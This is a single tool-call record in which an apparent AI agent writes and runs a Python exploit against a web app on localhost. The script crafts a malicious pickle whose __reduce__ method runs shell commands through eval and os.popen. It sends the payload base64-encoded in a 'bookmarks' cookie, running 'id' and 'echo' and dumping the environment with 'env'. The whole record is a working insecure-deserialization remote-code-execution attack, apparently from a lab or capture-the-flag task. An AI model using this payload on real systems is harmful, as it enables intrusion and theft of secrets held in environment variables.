# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/pk.py \u003c\u003c'PY'\nimport pickle, base64, urllib.request, sys\n\nclass R:\n    def __init__(self, cmd):\n        self.cmd = cmd\n    def __reduce__(self):\n        return (eval, (\"__import__('os').popen(%r).read()\" % self.cmd,))\n\ndef enc(obj):\n    return base64.b64encode(pickle.dumps(obj, protocol=4)).decode()\n\ndef send(cookie, path='/list'):\n    req = urllib.request.Request('http://127.0.0.1:32966' + path)\n    if cookie:\n        req.add_header('Cookie', 'bookmarks=' + cookie)\n    try:\n        with urllib.request.urlopen(req, timeout=10) as r:\n            body = r.read().decode('utf-8', 'replace')\n            return r.status, body\n    except Exception as e:\n        return None, repr(e)\n\nprint('=== baseline no cookie ===')\nst, body = send(None)\nprint(st, len(body))\n\nprint('=== marker list ===')\nst, body = send(enc(['MARKER123']))\nprint(st, len(body))\nimport re\nfor line in body.splitlines():\n    if 'MARKER' in line:\n        print('HIT:', line.strip())\n\ncmds = [\n  \"id\",\n  \"echo RCEMARK_OK\",\n  \"env\",\n]\nfor c in cmds:\n    print('=== rce:', c, '===')\n    st, body = send(enc(R(c)))\n    print('status', st, 'len', len(body))\n    print(body[:1500] if body else body)\nPY\npython3 /tmp/pk.py","timeout":60},"identifier":"pickle_rce_probe"}
```

